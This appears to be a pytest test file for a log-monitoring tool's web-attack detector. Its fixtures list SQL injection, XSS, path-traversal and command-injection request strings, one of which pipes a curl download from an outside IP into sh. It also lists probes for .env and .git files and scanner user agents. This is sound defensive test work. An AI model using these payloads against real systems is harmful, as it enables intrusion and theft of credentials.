import pytest
from helpers import req

from logsentry.config import Config
from logsentry.detectors.web import decode, detect_web
from logsentry.findings import Severity


def rules(findings):
    return sorted(f.rule_id for f in findings)


@pytest.mark.parametrize("target,rule", [
    ("/api/products?id=1%27%20AND%201%3D1--%20-", "LS-WEB-002"),
    ("/api/products?id=1%20UNION%20ALL%20SELECT%20NULL,NULL--", "LS-WEB-002"),
    ("/item?id=1%27%20AND%20SLEEP(5)--", "LS-WEB-002"),
    ("/item?id=1;%20WAITFOR%20DELAY%20%270:0:5%27", "LS-WEB-002"),
    ("/x?q=select%20*%20from%20information_schema.tables", "LS-WEB-002"),
    ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "LS-WEB-003"),
    ("/search?q=%22%3E%3Csvg/onload%3Dalert(1)%3E", "LS-WEB-003"),
    ("/go?next=javascript:alert(document.cookie)", "LS-WEB-003"),
    ("/download?file=../../../../etc/passwd", "LS-WEB-004"),
    ("/static/..%252f..%252fetc%252fshadow", "LS-WEB-004"),          # double-encoded
    ("/index.php?page=php://filter/resource=index", "LS-WEB-004"),
    ("/ping?host=127.0.0.1;whoami", "LS-WEB-005"),
    ("/tools?cmd=$(curl%20http://203.0.113.9/x|sh)", "LS-WEB-005"),
    ("/.env", "LS-WEB-006"),
    ("/.git/config", "LS-WEB-006"),
    ("/backup.sql.gz", "LS-WEB-006"),
    ("/wp-config.php.bak", "LS-WEB-006"),
])
def test_attack_signatures(target, rule):
    found = detect_web([req(target=target, status=404)], Config())
    assert rule in rules(found), rules(found)


@pytest.mark.parametrize("target", [
    "/blog/union-station-renovation",
    "/products?sort=select&order=desc",
    "/search?q=dot%20dot%20slash",
    "/about-scripting-languages",
    "/docs/environment-variables",
    "/static/app.js",
    "/api/products?page=2&size=10",
    "/blog/how-to-use-curl",
    "/settings?theme=dark;font=mono",
])
def test_benign_urls_do_not_match(target):
    assert detect_web([req(target=target)], Config()) == []


def test_2xx_response_escalates_severity():
    target = "/api/products?id=1%20UNION%20SELECT%201,2--"
    failed_only = detect_web([req(target=target, status=500)], Config())[0]
    assert failed_only.severity is Severity.HIGH
    succeeded = detect_web([req(target=target, status=200)], Config())[0]
    assert succeeded.severity is Severity.CRITICAL
    assert succeeded.details["successful_2xx"] == 1


def test_medium_signature_escalates_to_high_on_2xx():
    f = detect_web([req(target="/.env", status=200)], Config())[0]
    assert f.rule_id == "LS-WEB-006" and f.severity is Severity.HIGH


def test_findings_are_grouped_per_ip():
    reqs = [req(ip="203.0.113.1", target="/.env"), req(ip="203.0.113.1", target="/.git/config"),
            req(ip="203.0.113.2", target="/.env")]
    found = [f for f in detect_web(reqs, Config()) if f.rule_id == "LS-WEB-006"]
    assert sorted((f.ip, f.count) for f in found) == [("203.0.113.1", 2), ("203.0.113.2", 1)]


@pytest.mark.parametrize("ua,tool", [
    ("sqlmap/1.8.2#stable (https://sqlmap.org)", "sqlmap"),
    ("Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)", "nikto"),
    ("Fuzz Faster U Fool v2.1.0-dev", "ffuf"),
    ("gobuster/3.6", "gobuster"),
    ("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "nmap"),
])
def test_scanner_user_agents(ua, tool):
    found = detect_web([req(ua=ua)], Config())
    assert [f.details["tool"] for f in found if f.rule_id == "LS-WEB-001"] == [tool]


def test_normal_browser_is_not_a_scanner():
    assert detect_web([req()], Config()) == []


def test_404_burst_inside_window():
    reqs = [req(target=f"/w{i}", status=404, seconds=i) for i in range(50)]
    found = detect_web(reqs, Config())
    assert rules(found) == ["LS-WEB-007"]
    assert found[0].details["distinct_paths"] == 50


def test_404s_spread_over_time_are_not_a_burst():
    reqs = [req(target=f"/w{i}", status=404, seconds=i * 120) for i in range(60)]
    assert detect_web(reqs, Config()) == []


def test_request_flood():
    reqs = [req(seconds=i * 0.1) for i in range(300)]
    assert "LS-WEB-008" in rules(detect_web(reqs, Config()))
    slow = [req(seconds=i) for i in range(300)]       # 300 requests over 5 minutes
    assert "LS-WEB-008" not in rules(detect_web(slow, Config()))


def test_login_bruteforce_counts_posts_only():
    posts = [req(method="POST", target="/wp-login.php", seconds=i) for i in range(20)]
    assert "LS-WEB-009" in rules(detect_web(posts, Config()))
    gets = [req(method="GET", target="/wp-login.php", seconds=i) for i in range(40)]
    assert "LS-WEB-009" not in rules(detect_web(gets, Config()))


def test_login_bruteforce_matches_path_not_query():
    posts = [req(method="POST", target="/comment?redirect=/login", seconds=i) for i in range(30)]
    assert "LS-WEB-009" not in rules(detect_web(posts, Config()))


def test_decode_handles_double_encoding():
    assert decode("%252e%252e%252f") == "../"
    assert decode("a+b%20c") == "a b c"


def test_ignored_ip_is_skipped():
    cfg = Config(ignore=Config.parse_networks(["203.0.113.5/32"]))
    assert detect_web([req(target="/.env")], cfg) == []
